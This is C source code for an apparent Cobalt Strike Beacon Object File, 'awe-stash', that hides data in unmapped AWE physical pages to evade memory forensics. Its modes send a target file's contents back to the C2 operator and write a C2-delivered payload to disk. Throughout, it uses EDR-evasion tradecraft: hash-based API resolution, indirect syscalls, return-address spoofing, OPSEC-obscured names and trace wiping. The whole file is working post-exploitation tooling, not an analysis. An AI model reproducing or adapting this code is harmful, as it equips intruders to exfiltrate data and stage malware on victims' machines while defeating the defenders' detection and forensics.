/*
 * awe-stash -- AWE (Address Windowing Extensions) physical page staging.
 *
 * Novel primitive chain:
 *
 *   NtAllocateVirtualMemory(MEM_RESERVE|MEM_PHYSICAL) reserves a virtual
 *   address window for AWE.  NtAllocateUserPhysicalPages allocates locked
 *   physical pages (not tracked by WSLEs, never paged to disk, requires
 *   SeLockMemoryPrivilege).  NtMapUserPhysicalPages maps the physical
 *   pages into the reserved window.  After reading source data into the
 *   mapped view, NtMapUserPhysicalPages(VA, count, NULL) unmaps all
 *   pages.  During this "dark period," data persists ONLY as orphaned
 *   physical pages with no virtual mapping -- invisible to
 *   NtQueryVirtualMemory, ReadProcessMemory, minidumps, working-set
 *   enumeration, and pagefile.  NtMapUserPhysicalPages remaps the same
 *   PFNs to recover the data, then NtWriteFile writes it to the
 *   destination.
 *
 *   Three operational modes:
 *
 *   stash  (mode 0): src -> dark -> dst.  Reads a source file into AWE
 *          pages, enters dark period, remaps, writes to destination.
 *
 *   load   (mode 1): src -> dark -> beacon.  Reads a source file into
 *          AWE pages, enters dark period, remaps, outputs data via
 *          BeaconOutput for operator retrieval.
 *
 *   drop   (mode 2): beacon -> dark -> dst.  Receives binary payload
 *          from C2, stages in AWE pages through dark period, writes
 *          to destination file.
 *
 * Requires SeLockMemoryPrivilege (present in SYSTEM token, not standard
 * admin).  x64 only.
 *
 * All module/export resolution via PEB walk + DJB2 hash (zero string
 * residue).  NT syscalls via Hell's Hall + indirect gadget + return-
 * address spoofing.
 *
 * Args (operator):
 *   1. short:    mode (0=stash, 1=load, 2=drop)
 *   2. z-string: src_path (modes 0, 1) or dst_path (mode 2)
 *   3. z-string: dst_path (mode 0 only)
 *   4. b-binary: payload data (mode 2 only)
 */

#include <windows.h>

#ifdef TEST
#  undef DECLSPEC_IMPORT
#  define DECLSPEC_IMPORT
#endif

#include "beacon.h"

#ifndef _NTSTATUS_DEFINED
typedef LONG NTSTATUS;
#define _NTSTATUS_DEFINED
#endif

#define NT_SUCCESS(s) ((NTSTATUS)(s) >= 0)

/* ======================================================================
 * Infrastructure headers (order matters: resolve -> spoof -> syscall)
 * ====================================================================== */

#include "resolve.h"
#include "spoof.h"
#include "syscall.h"

/* ======================================================================
 * DJB2 hash constants
 * ====================================================================== */

/* AWE syscalls (ntdll) */
#define H_NtAllocateUserPhysicalPages   0x7b693dd8u
#define H_NtMapUserPhysicalPagesScatter 0xa4b5b2a7u
#define H_NtMapUserPhysicalPages        0x74e90b31u
#define H_NtFreeUserPhysicalPages       0xd6db28f5u

/* VM syscalls (ntdll) */
#define H_NtAllocateVirtualMemory       0x6793c34cu
#define H_NtFreeVirtualMemory           0x471aa7e9u

/* File I/O syscalls (ntdll) */
#define H_NtReadFile                    0x2e979ae3u
#define H_NtWriteFile                   0xd69326b2u
#define H_NtQueryInformationFile        0x4725f863u
/* NtClose defined in resolve.h: 0x8b8e133du */

/* Non-syscall ntdll exports */
#define H_RtlAdjustPrivilege            0x30e19609u
#define H_RtlAllocateHeap              0xc0b381dau
#define H_RtlFreeHeap                  0x70ba71d7u

/* kernel32/kernelbase */
#define H_CreateFileW                   0xeb96c610u
#define H_GetProcessHeap                0xc6580d02u

/* ======================================================================
 * NT structure definitions (avoid SDK dependency)
 * ====================================================================== */

typedef struct _IO_STATUS_BLOCK_L {
    union {
        NTSTATUS Status;
        PVOID    Pointer;
    };
    ULONG_PTR Information;
} IO_STATUS_BLOCK_L;

typedef struct _FILE_STANDARD_INFORMATION_L {
    LARGE_INTEGER AllocationSize;
    LARGE_INTEGER EndOfFile;
    ULONG         NumberOfLinks;
    BOOLEAN       DeletePending;
    BOOLEAN       Directory;
} FILE_STANDARD_INFORMATION_L;

/* ======================================================================
 * Constants
 * ====================================================================== */

#define SE_LOCK_MEMORY_PRIVILEGE  4
#define MEM_RESERVE_L             0x00002000u
#define MEM_PHYSICAL_L            0x00400000u
#define MEM_RELEASE_L             0x00008000u
#define AWE_ALLOC_TYPE            (MEM_RESERVE_L | MEM_PHYSICAL_L)
#define PAGE_RW                   0x04u
#define PAGE_SIZE_L               0x1000u
#define IO_CHUNK                  (64u * 1024u)
#define MAX_FILE_SIZE             (16 * 1024 * 1024)
#define FileStandardInformation_L 5

#ifndef STATUS_END_OF_FILE
#define STATUS_END_OF_FILE        ((NTSTATUS)0xC0000011L)
#endif

#ifndef STATUS_PRIVILEGE_NOT_HELD
#define STATUS_PRIVILEGE_NOT_HELD ((NTSTATUS)0xC0000061L)
#endif

/* ======================================================================
 * Function pointer typedefs for non-syscall APIs
 * ====================================================================== */

typedef NTSTATUS (NTAPI *FN_RtlAdjustPrivilege)(
    ULONG Privilege, BOOLEAN Enable, BOOLEAN CurrentThread,
    PBOOLEAN WasEnabled);

typedef HANDLE (WINAPI *FN_CreateFileW)(
    LPCWSTR lpFileName, DWORD dwDesiredAccess, DWORD dwShareMode,
    LPSECURITY_ATTRIBUTES lpSecurityAttributes, DWORD dwCreationDisposition,
    DWORD dwFlagsAndAttributes, HANDLE hTemplateFile);

typedef HANDLE  (WINAPI *FN_GetProcessHeap)(void);
typedef LPVOID  (NTAPI  *FN_RtlAllocateHeap)(HANDLE, ULONG, SIZE_T);
typedef BOOLEAN (NTAPI  *FN_RtlFreeHeap)(HANDLE, ULONG, LPVOID);

/* ======================================================================
 * Resolved API table
 * ====================================================================== */

static struct {
    FN_RtlAdjustPrivilege  pRtlAdjPriv;
    FN_CreateFileW         pCreateFileW;
    FN_GetProcessHeap      pGetProcessHeap;
    FN_RtlAllocateHeap     pRtlAllocateHeap;
    FN_RtlFreeHeap         pRtlFreeHeap;
} g_api;

/* cli4bofs EAX zeroing -- volatile prevents dead-store elimination. */
static volatile int g_init = 1;

/* ======================================================================
 * Syscall entry indices
 * ====================================================================== */

enum {
    SCI_ALLOC_VM = 0,
    SCI_FREE_VM,
    SCI_ALLOC_PHYS,
    SCI_MAP_PHYS,
    SCI_MAP_PHYS_SCATTER,
    SCI_FREE_PHYS,
    SCI_READ_FILE,
    SCI_WRITE_FILE,
    SCI_QUERY_INFO,
    SCI_CLOSE,
    SCI_COUNT              /* = 10 */
};

/* ======================================================================
 * Helpers
 * ====================================================================== */

static void bof_zero(volatile BYTE *dst, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = 0;
}

static PVOID heap_alloc(SIZE_T size)
{
    return g_api.pRtlAllocateHeap(g_api.pGetProcessHeap(), 0, size);
}

static void heap_free(PVOID ptr)
{
    if (ptr) g_api.pRtlFreeHeap(g_api.pGetProcessHeap(), 0, ptr);
}

/*
 * Build wide-char path from ASCII DOS path.
 * Returns wide-char count (excluding NUL), or 0 on failure.
 */
static int build_wide_path(const char *path, int pathLen,
                           wchar_t *buf, int bufMax)
{
    int i, pos = 0;
    if (bufMax < 4 || pathLen < 2) return 0;
    for (i = 0; i < pathLen && path[i] && pos < bufMax - 1; i++)
        buf[pos++] = (wchar_t)(unsigned char)path[i];
    buf[pos] = L'\0';
    return pos;
}

/* ======================================================================
 * resolve_all -- resolve all non-syscall APIs via PEB walk.
 * Returns 1 on success, 0 on failure.
 * ====================================================================== */

static int resolve_all(PVOID ntdll, PVOID k32base, PVOID kbBase)
{
    g_api.pRtlAdjPriv = (FN_RtlAdjustPrivilege)
        resolve_export(ntdll, H_RtlAdjustPrivilege);

    g_api.pRtlAllocateHeap = (FN_RtlAllocateHeap)
        resolve_export(ntdll, H_RtlAllocateHeap);
    g_api.pRtlFreeHeap = (FN_RtlFreeHeap)
        resolve_export(ntdll, H_RtlFreeHeap);

    /* CreateFileW from kernel32 (or kernelbase fallback) */
    g_api.pCreateFileW = (FN_CreateFileW)
        resolve_export(k32base, H_CreateFileW);
    if (!g_api.pCreateFileW && kbBase)
        g_api.pCreateFileW = (FN_CreateFileW)
            resolve_export(kbBase, H_CreateFileW);

    /* GetProcessHeap: try kernelbase first, then kernel32 */
    if (kbBase)
        g_api.pGetProcessHeap = (FN_GetProcessHeap)
            resolve_export(kbBase, H_GetProcessHeap);
    if (!g_api.pGetProcessHeap)
        g_api.pGetProcessHeap = (FN_GetProcessHeap)
            resolve_export(k32base, H_GetProcessHeap);

    if (!g_api.pRtlAdjPriv || !g_api.pCreateFileW ||
        !g_api.pRtlAllocateHeap || !g_api.pRtlFreeHeap ||
        !g_api.pGetProcessHeap)
        return 0;

    return 1;
}

/* ======================================================================
 * open_file -- CreateFileW wrapper (resolved from kernel32).
 * Returns HANDLE or INVALID_HANDLE_VALUE.
 * ====================================================================== */

static HANDLE open_file(wchar_t *wPath, DWORD access, DWORD disposition)
{
    return g_api.pCreateFileW(
        wPath,
        access,
        0x00000001u,  /* FILE_SHARE_READ */
        NULL,
        disposition,
        0x00000080u,  /* FILE_ATTRIBUTE_NORMAL */
        NULL);
}

/* ======================================================================
 * query_file_size -- NtQueryInformationFile for EndOfFile.
 * Returns file size in bytes, or -1 on failure.
 * ====================================================================== */

static LONGLONG query_file_size(SC_ENTRY sc[], HANDLE hFile)
{
    NTSTATUS                    st;
    IO_STATUS_BLOCK_L           iosb;
    FILE_STANDARD_INFORMATION_L fsi;

    bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
    bof_zero((volatile BYTE *)&fsi, sizeof(fsi));

    st = ISYSCALL5(&sc[SCI_QUERY_INFO],
        hFile, &iosb, &fsi,
        (ULONG)sizeof(fsi),
        FileStandardInformation_L);

    if (!NT_SUCCESS(st)) return -1;
    return fsi.EndOfFile.QuadPart;
}

/* ======================================================================
 * read_into_view -- NtReadFile from hFile into buffer in IO_CHUNK pieces.
 * Returns bytes read, or -1 on failure.
 * ====================================================================== */

static int read_into_view(SC_ENTRY sc[], HANDLE hFile,
                          PVOID viewBase, int totalSize)
{
    int            offset = 0;
    NTSTATUS       st;
    IO_STATUS_BLOCK_L iosb;
    LARGE_INTEGER  byteOff;

    while (offset < totalSize) {
        int chunk = totalSize - offset;
        if (chunk > (int)IO_CHUNK) chunk = (int)IO_CHUNK;

        bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
        byteOff.QuadPart = (LONGLONG)offset;

        st = ISYSCALL9(&sc[SCI_READ_FILE],
            hFile, NULL, NULL, NULL,
            &iosb,
            (PVOID)((BYTE *)viewBase + offset),
            (ULONG)chunk,
            &byteOff, NULL);

        if (st == STATUS_END_OF_FILE) break;
        if (!NT_SUCCESS(st)) return -1;
        if (iosb.Information == 0) break;
        offset += (int)iosb.Information;
    }
    return offset;
}

/* ======================================================================
 * write_from_view -- NtWriteFile from buffer to hFile in IO_CHUNK pieces.
 * Returns bytes written, or -1 on failure.
 * ====================================================================== */

static int write_from_view(SC_ENTRY sc[], HANDLE hFile,
                           PVOID viewBase, int totalSize)
{
    int            offset = 0;
    NTSTATUS       st;
    IO_STATUS_BLOCK_L iosb;
    LARGE_INTEGER  byteOff;

    while (offset < totalSize) {
        int chunk = totalSize - offset;
        if (chunk > (int)IO_CHUNK) chunk = (int)IO_CHUNK;

        bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
        byteOff.QuadPart = (LONGLONG)offset;

        st = ISYSCALL9(&sc[SCI_WRITE_FILE],
            hFile, NULL, NULL, NULL,
            &iosb,
            (PVOID)((BYTE *)viewBase + offset),
            (ULONG)chunk,
            &byteOff, NULL);

        if (!NT_SUCCESS(st)) return -1;
        offset += (int)iosb.Information;
    }
    return offset;
}

/* ======================================================================
 * Page lifecycle helpers (names deliberately non-descriptive for OPSEC)
 * ====================================================================== */

/* Reserve virtual window with MEM_RESERVE|MEM_PHYSICAL. */
static PVOID win_reserve(SC_ENTRY sc[], SIZE_T regionSize)
{
    PVOID     baseAddr = NULL;
    SIZE_T    rSize    = regionSize;
    NTSTATUS  st;

    st = ISYSCALL6(&sc[SCI_ALLOC_VM],
        (HANDLE)(LONG_PTR)-1,
        &baseAddr,
        (ULONG_PTR)0,
        &rSize,
        AWE_ALLOC_TYPE,
        PAGE_RW);

    if (!NT_SUCCESS(st)) return NULL;
    return baseAddr;
}

/* Allocate locked physical pages. Returns actual count, or 0. */
static ULONG_PTR pg_lock(SC_ENTRY sc[], ULONG_PTR pageCount,
                         ULONG_PTR *pfnArr)
{
    ULONG_PTR actual = pageCount;
    NTSTATUS  st;

    st = ISYSCALL3(&sc[SCI_ALLOC_PHYS],
        (HANDLE)(LONG_PTR)-1,
        &actual,
        pfnArr);

    if (!NT_SUCCESS(st)) return 0;
    return actual;
}

/* Map/unmap physical pages. pfnArr = NULL unmaps all. */
static NTSTATUS pg_bind(SC_ENTRY sc[], PVOID baseAddr,
                        ULONG_PTR pageCount, ULONG_PTR *pfnArr)
{
    return ISYSCALL3(&sc[SCI_MAP_PHYS],
        baseAddr, pageCount, pfnArr);
}

/* Release locked physical pages. */
static NTSTATUS pg_unlock(SC_ENTRY sc[], ULONG_PTR pageCount,
                          ULONG_PTR *pfnArr)
{
    ULONG_PTR cnt = pageCount;
    return ISYSCALL3(&sc[SCI_FREE_PHYS],
        (HANDLE)(LONG_PTR)-1,
        &cnt,
        pfnArr);
}

/* Release virtual window. */
static NTSTATUS win_release(SC_ENTRY sc[], PVOID baseAddr)
{
    SIZE_T zero = 0;
    return ISYSCALL4(&sc[SCI_FREE_VM],
        (HANDLE)(LONG_PTR)-1,
        &baseAddr,
        &zero,
        MEM_RELEASE_L);
}

/* ======================================================================
 * do_stash -- mode 0: src -> dark -> dst
 * ====================================================================== */

static int do_stash(SC_ENTRY sc[], wchar_t *wSrc, wchar_t *wDst)
{
    HANDLE     hSrc   = INVALID_HANDLE_VALUE;
    HANDLE     hDst   = INVALID_HANDLE_VALUE;
    PVOID      base   = NULL;
    ULONG_PTR *pfn    = NULL;
    LONGLONG   fsize;
    ULONG_PTR  pageCnt;
    SIZE_T     regionSz;
    ULONG_PTR  actual;
    int        bytesRead, bytesWritten;
    NTSTATUS   st;

    /* Open source for reading */
    hSrc = open_file(wSrc, 0x80000000u /* GENERIC_READ */, 3 /* OPEN_EXISTING */);
    if (hSrc == INVALID_HANDLE_VALUE) {
        BeaconPrintf(CALLBACK_ERROR, "e: src open");
        return 0;
    }

    /* Query file size */
    fsize = query_file_size(sc, hSrc);
    if (fsize <= 0 || fsize > MAX_FILE_SIZE) {
        BeaconPrintf(CALLBACK_ERROR, "e: size %lld", fsize);
        ISYSCALL1(&sc[SCI_CLOSE], hSrc);
        return 0;
    }

    pageCnt  = (ULONG_PTR)((fsize + PAGE_SIZE_L - 1) / PAGE_SIZE_L);
    regionSz = pageCnt * PAGE_SIZE_L;

    /* Allocate PFN array on heap */
    pfn = (ULONG_PTR *)heap_alloc(pageCnt * sizeof(ULONG_PTR));
    if (!pfn) {
        BeaconPrintf(CALLBACK_ERROR, "e: heap");
        ISYSCALL1(&sc[SCI_CLOSE], hSrc);
        return 0;
    }
    bof_zero((volatile BYTE *)pfn, pageCnt * sizeof(ULONG_PTR));

    /* Step 1: Reserve virtual window */
    base = win_reserve(sc, regionSz);
    if (!base) {
        BeaconPrintf(CALLBACK_ERROR, "e: vm reserve");
        goto fail_src;
    }

    /* Step 2: Allocate physical pages */
    actual = pg_lock(sc, pageCnt, pfn);
    if (actual < pageCnt) {
        BeaconPrintf(CALLBACK_ERROR, "e: pg lock %llu/%llu",
                     (unsigned long long)actual, (unsigned long long)pageCnt);
        goto fail_window;
    }

    /* Step 3: Map pages into window */
    st = pg_bind(sc, base, pageCnt, pfn);
    if (!NT_SUCCESS(st)) {
        BeaconPrintf(CALLBACK_ERROR, "e: bind 0x%08x", (unsigned int)st);
        goto fail_phys;
    }

    /* Step 4: Read source into mapped view */
    bytesRead = read_into_view(sc, hSrc, base, (int)fsize);
    ISYSCALL1(&sc[SCI_CLOSE], hSrc);
    hSrc = INVALID_HANDLE_VALUE;

    if (bytesRead < 0) {
        BeaconPrintf(CALLBACK_ERROR, "e: read");
        goto fail_mapped;
    }

    /* Step 5: UNMAP -- dark period begins */
    pg_bind(sc, base, pageCnt, NULL);

    /* === DARK PERIOD === */

    /* Step 6: REMAP -- dark period ends */
    st = pg_bind(sc, base, pageCnt, pfn);
    if (!NT_SUCCESS(st)) {
        BeaconPrintf(CALLBACK_ERROR, "e: rebind 0x%08x", (unsigned int)st);
        goto fail_phys;
    }

    /* Step 7: Write to destination */
    hDst = open_file(wDst, 0x40000000u /* GENERIC_WRITE */, 2 /* CREATE_ALWAYS */);
    if (hDst == INVALID_HANDLE_VALUE) {
        BeaconPrintf(CALLBACK_ERROR, "e: dst open");
        goto fail_mapped;
    }

    bytesWritten = write_from_view(sc, hDst, base, bytesRead);
    ISYSCALL1(&sc[SCI_CLOSE], hDst);

    if (bytesWritten < 0) {
        BeaconPrintf(CALLBACK_ERROR, "e: write");
        goto fail_mapped;
    }

    /* Step 8: Cleanup */
    pg_bind(sc, base, pageCnt, NULL);
    pg_unlock(sc, pageCnt, pfn);
    win_release(sc, base);
    bof_zero((volatile BYTE *)pfn, pageCnt * sizeof(ULONG_PTR));
    heap_free(pfn);

    BeaconPrintf(CALLBACK_OUTPUT, "S %d", bytesWritten);
    return 1;

fail_mapped:
    pg_bind(sc, base, pageCnt, NULL);
fail_phys:
    pg_unlock(sc, pageCnt, pfn);
fail_window:
    win_release(sc, base);
fail_src:
    if (hSrc != INVALID_HANDLE_VALUE) ISYSCALL1(&sc[SCI_CLOSE], hSrc);
    bof_zero((volatile BYTE *)pfn, pageCnt * sizeof(ULONG_PTR));
    heap_free(pfn);
    return 0;
}

/* ======================================================================
 * do_load -- mode 1: src -> dark -> beacon (BeaconOutput)
 * ====================================================================== */

static int do_load(SC_ENTRY sc[], wchar_t *wSrc)
{
    HANDLE     hSrc   = INVALID_HANDLE_VALUE;
    PVOID      base   = NULL;
    ULONG_PTR *pfn    = NULL;
    LONGLONG   fsize;
    ULONG_PTR  pageCnt;
    SIZE_T     regionSz;
    ULONG_PTR  actual;
    int        bytesRead;
    NTSTATUS   st;

    hSrc = open_file(wSrc, 0x80000000u, 3);
    if (hSrc == INVALID_HANDLE_VALUE) {
        BeaconPrintf(CALLBACK_ERROR, "e: src open");
        return 0;
    }

    fsize = query_file_size(sc, hSrc);
    if (fsize <= 0 || fsize > MAX_FILE_SIZE) {
        BeaconPrintf(CALLBACK_ERROR, "e: size %lld", fsize);
        ISYSCALL1(&sc[SCI_CLOSE], hSrc);
        return 0;
    }

    pageCnt  = (ULONG_PTR)((fsize + PAGE_SIZE_L - 1) / PAGE_SIZE_L);
    regionSz = pageCnt * PAGE_SIZE_L;

    pfn = (ULONG_PTR *)heap_alloc(pageCnt * sizeof(ULONG_PTR));
    if (!pfn) {
        BeaconPrintf(CALLBACK_ERROR, "e: heap");
        ISYSCALL1(&sc[SCI_CLOSE], hSrc);
        return 0;
    }
    bof_zero((volatile BYTE *)pfn, pageCnt * sizeof(ULONG_PTR));

    base = win_reserve(sc, regionSz);
    if (!base) {
        BeaconPrintf(CALLBACK_ERROR, "e: vm reserve");
        goto fail_src;
    }

    actual = pg_lock(sc, pageCnt, pfn);
    if (actual < pageCnt) {
        BeaconPrintf(CALLBACK_ERROR, "e: pg lock");
        goto fail_window;
    }

    st = pg_bind(sc, base, pageCnt, pfn);
    if (!NT_SUCCESS(st)) {
        BeaconPrintf(CALLBACK_ERROR, "e: bind");
        goto fail_phys;
    }

    bytesRead = read_into_view(sc, hSrc, base, (int)fsize);
    ISYSCALL1(&sc[SCI_CLOSE], hSrc);
    hSrc = INVALID_HANDLE_VALUE;

    if (bytesRead < 0) {
        BeaconPrintf(CALLBACK_ERROR, "e: read");
        goto fail_mapped;
    }

    /* Dark period */
    pg_bind(sc, base, pageCnt, NULL);

    /* Remap */
    st = pg_bind(sc, base, pageCnt, pfn);
    if (!NT_SUCCESS(st)) {
        BeaconPrintf(CALLBACK_ERROR, "e: rebind");
        goto fail_phys;
    }

    /* Output to beacon */
    if (bytesRead > 0)
        BeaconOutput(CALLBACK_OUTPUT, (const char *)base, bytesRead);

    /* Cleanup */
    pg_bind(sc, base, pageCnt, NULL);
    pg_unlock(sc, pageCnt, pfn);
    win_release(sc, base);
    bof_zero((volatile BYTE *)pfn, pageCnt * sizeof(ULONG_PTR));
    heap_free(pfn);

    BeaconPrintf(CALLBACK_OUTPUT, "L %d", bytesRead);
    return 1;

fail_mapped:
    pg_bind(sc, base, pageCnt, NULL);
fail_phys:
    pg_unlock(sc, pageCnt, pfn);
fail_window:
    win_release(sc, base);
fail_src:
    if (hSrc != INVALID_HANDLE_VALUE) ISYSCALL1(&sc[SCI_CLOSE], hSrc);
    bof_zero((volatile BYTE *)pfn, pageCnt * sizeof(ULONG_PTR));
    heap_free(pfn);
    return 0;
}

/* ======================================================================
 * do_drop -- mode 2: beacon -> dark -> dst
 * ====================================================================== */

static int do_drop(SC_ENTRY sc[], const char *data, int dataLen,
                   wchar_t *wDst)
{
    HANDLE     hDst   = INVALID_HANDLE_VALUE;
    PVOID      base   = NULL;
    ULONG_PTR *pfn    = NULL;
    ULONG_PTR  pageCnt;
    SIZE_T     regionSz;
    ULONG_PTR  actual;
    int        bytesWritten;
    NTSTATUS   st;

    pageCnt  = (ULONG_PTR)((dataLen + PAGE_SIZE_L - 1) / PAGE_SIZE_L);
    regionSz = pageCnt * PAGE_SIZE_L;

    pfn = (ULONG_PTR *)heap_alloc(pageCnt * sizeof(ULONG_PTR));
    if (!pfn) {
        BeaconPrintf(CALLBACK_ERROR, "e: heap");
        return 0;
    }
    bof_zero((volatile BYTE *)pfn, pageCnt * sizeof(ULONG_PTR));

    base = win_reserve(sc, regionSz);
    if (!base) {
        BeaconPrintf(CALLBACK_ERROR, "e: vm reserve");
        goto fail;
    }

    actual = pg_lock(sc, pageCnt, pfn);
    if (actual < pageCnt) {
        BeaconPrintf(CALLBACK_ERROR, "e: pg lock");
        goto fail_window;
    }

    st = pg_bind(sc, base, pageCnt, pfn);
    if (!NT_SUCCESS(st)) {
        BeaconPrintf(CALLBACK_ERROR, "e: bind");
        goto fail_phys;
    }

    /* Copy C2 payload into mapped view */
    {
        int i;
        volatile BYTE *dst = (volatile BYTE *)base;
        for (i = 0; i < dataLen; i++)
            dst[i] = (BYTE)data[i];
    }

    /* Dark period */
    pg_bind(sc, base, pageCnt, NULL);

    /* Remap */
    st = pg_bind(sc, base, pageCnt, pfn);
    if (!NT_SUCCESS(st)) {
        BeaconPrintf(CALLBACK_ERROR, "e: rebind");
        goto fail_phys;
    }

    /* Write to destination */
    hDst = open_file(wDst, 0x40000000u, 2);
    if (hDst == INVALID_HANDLE_VALUE) {
        BeaconPrintf(CALLBACK_ERROR, "e: dst open");
        goto fail_mapped;
    }

    bytesWritten = write_from_view(sc, hDst, base, dataLen);
    ISYSCALL1(&sc[SCI_CLOSE], hDst);

    if (bytesWritten < 0) {
        BeaconPrintf(CALLBACK_ERROR, "e: write");
        goto fail_mapped;
    }

    /* Cleanup */
    pg_bind(sc, base, pageCnt, NULL);
    pg_unlock(sc, pageCnt, pfn);
    win_release(sc, base);
    bof_zero((volatile BYTE *)pfn, pageCnt * sizeof(ULONG_PTR));
    heap_free(pfn);

    BeaconPrintf(CALLBACK_OUTPUT, "D %d", bytesWritten);
    return 1;

fail_mapped:
    pg_bind(sc, base, pageCnt, NULL);
fail_phys:
    pg_unlock(sc, pageCnt, pfn);
fail_window:
    win_release(sc, base);
fail:
    bof_zero((volatile BYTE *)pfn, pageCnt * sizeof(ULONG_PTR));
    heap_free(pfn);
    return 0;
}

/* ======================================================================
 * go() -- BOF entry point
 * ====================================================================== */

void go(char *args, int len)
{
#ifndef _WIN64
    (void)args; (void)len;
    BeaconPrintf(CALLBACK_ERROR, "x64 only");
    g_init = 0;
    return;
#else
    datap     parser;
    short     mode;
    char     *path1    = NULL;
    int       path1Len = 0;
    char     *path2    = NULL;
    int       path2Len = 0;
    char     *payload  = NULL;
    int       payLen   = 0;

    PVOID     ntdll   = NULL;
    PVOID     k32base = NULL;
    PVOID     kbBase  = NULL;

    SC_ENTRY  sc[SCI_COUNT];
    int       i;
    BOOLEAN   wasEnabled = 0;
    NTSTATUS  st;

    wchar_t   wPath1[520];
    wchar_t   wPath2[520];
    int       wP1Chars, wP2Chars;

    static const DWORD sc_hashes[SCI_COUNT] = {
        H_NtAllocateVirtualMemory,
        H_NtFreeVirtualMemory,
        H_NtAllocateUserPhysicalPages,
        H_NtMapUserPhysicalPages,
        H_NtMapUserPhysicalPagesScatter,
        H_NtFreeUserPhysicalPages,
        H_NtReadFile,
        H_NtWriteFile,
        H_NtQueryInformationFile,
        H_NtClose
    };

    /* ---- Null-args guard ------------------------------------------ */
    if (!args || len < 6) {
        BeaconPrintf(CALLBACK_ERROR, "no args");
        g_init = 0; return;
    }

    /* ---- Parse args ----------------------------------------------- */
    BeaconDataParse(&parser, args, len);
    mode = BeaconDataShort(&parser);

    switch (mode) {
    case 0: /* stash: src_path + dst_path */
        path1 = BeaconDataExtract(&parser, &path1Len);
        path2 = BeaconDataExtract(&parser, &path2Len);
        if (!path1 || path1Len <= 1 || !path2 || path2Len <= 1) {
            BeaconPrintf(CALLBACK_ERROR, "args: src dst");
            g_init = 0; return;
        }
        break;

    case 1: /* load: src_path */
        path1 = BeaconDataExtract(&parser, &path1Len);
        if (!path1 || path1Len <= 1) {
            BeaconPrintf(CALLBACK_ERROR, "args: src");
            g_init = 0; return;
        }
        break;

    case 2: /* drop: dst_path + payload */
        path1 = BeaconDataExtract(&parser, &path1Len);
        payload = BeaconDataExtract(&parser, &payLen);
        if (!path1 || path1Len <= 1 || !payload || payLen <= 0) {
            BeaconPrintf(CALLBACK_ERROR, "args: dst data");
            g_init = 0; return;
        }
        if (payLen > MAX_FILE_SIZE) {
            BeaconPrintf(CALLBACK_ERROR, "data too large");
            g_init = 0; return;
        }
        break;

    default:
        BeaconPrintf(CALLBACK_ERROR, "mode: 0/1/2");
        g_init = 0; return;
    }

    /* ---- Module resolution ---------------------------------------- */
    ntdll   = resolve_module(H_NTDLL_DLL);
    k32base = resolve_module(H_KERNEL32_DLL);
    kbBase  = resolve_module(H_KERNELBASE_DLL);
    if (!ntdll || !k32base) {
        BeaconPrintf(CALLBACK_ERROR, "module resolve");
        g_init = 0; return;
    }

    /* ---- Resolve NT syscalls -------------------------------------- */
    for (i = 0; i < SCI_COUNT; i++) {
        if (!sc_resolve(ntdll, sc_hashes[i], &sc[i])) {
            BeaconPrintf(CALLBACK_ERROR, "sc resolve %d", i);
            g_init = 0; return;
        }
    }

    /* ---- Gadget + spoof init -------------------------------------- */
    if (!sc_init_gadget(ntdll)) {
        BeaconPrintf(CALLBACK_ERROR, "gadget");
        g_init = 0; return;
    }
    init_spoof(sc[SCI_CLOSE].fn_addr);

    /* ---- Resolve non-syscall APIs --------------------------------- */
    if (!resolve_all(ntdll, k32base, kbBase)) {
        BeaconPrintf(CALLBACK_ERROR, "api resolve");
        g_init = 0; return;
    }

    /* ---- Enable SeLockMemoryPrivilege ----------------------------- */
    st = g_api.pRtlAdjPriv(SE_LOCK_MEMORY_PRIVILEGE, 1, 0, &wasEnabled);
    if (!NT_SUCCESS(st)) {
        BeaconPrintf(CALLBACK_ERROR, "priv 0x%08x", (unsigned int)st);
        bof_zero((volatile BYTE *)sc, sizeof(sc));
        bof_zero((volatile BYTE *)&g_api, sizeof(g_api));
        g_init = 0; return;
    }

    /* ---- Build wide paths ----------------------------------------- */
    wP1Chars = build_wide_path(path1, path1Len, wPath1, 520);
    if (wP1Chars <= 0) {
        BeaconPrintf(CALLBACK_ERROR, "path1");
        if (!wasEnabled)
            g_api.pRtlAdjPriv(SE_LOCK_MEMORY_PRIVILEGE, 0, 0, &wasEnabled);
        bof_zero((volatile BYTE *)sc, sizeof(sc));
        bof_zero((volatile BYTE *)&g_api, sizeof(g_api));
        g_init = 0; return;
    }

    wP2Chars = 0;
    if (mode == 0 && path2) {
        wP2Chars = build_wide_path(path2, path2Len, wPath2, 520);
        if (wP2Chars <= 0) {
            BeaconPrintf(CALLBACK_ERROR, "path2");
            if (!wasEnabled)
                g_api.pRtlAdjPriv(SE_LOCK_MEMORY_PRIVILEGE, 0, 0, &wasEnabled);
            bof_zero((volatile BYTE *)sc, sizeof(sc));
            bof_zero((volatile BYTE *)&g_api, sizeof(g_api));
            bof_zero((volatile BYTE *)wPath1, sizeof(wPath1));
            g_init = 0; return;
        }
    }

    /* ---- Dispatch by mode ----------------------------------------- */
    switch (mode) {
    case 0:
        do_stash(sc, wPath1, wPath2);
        break;
    case 1:
        do_load(sc, wPath1);
        break;
    case 2:
        do_drop(sc, payload, payLen, wPath1);
        break;
    }

    /* ---- Restore privilege to original state ---------------------- */
    if (!wasEnabled)
        g_api.pRtlAdjPriv(SE_LOCK_MEMORY_PRIVILEGE, 0, 0, &wasEnabled);

    /* ---- Final cleanup -------------------------------------------- */
    bof_zero((volatile BYTE *)sc, sizeof(sc));
    bof_zero((volatile BYTE *)&g_api, sizeof(g_api));
    bof_zero((volatile BYTE *)wPath1, sizeof(wPath1));
    bof_zero((volatile BYTE *)wPath2, sizeof(wPath2));

    g_init = 0;
#endif /* _WIN64 */
}
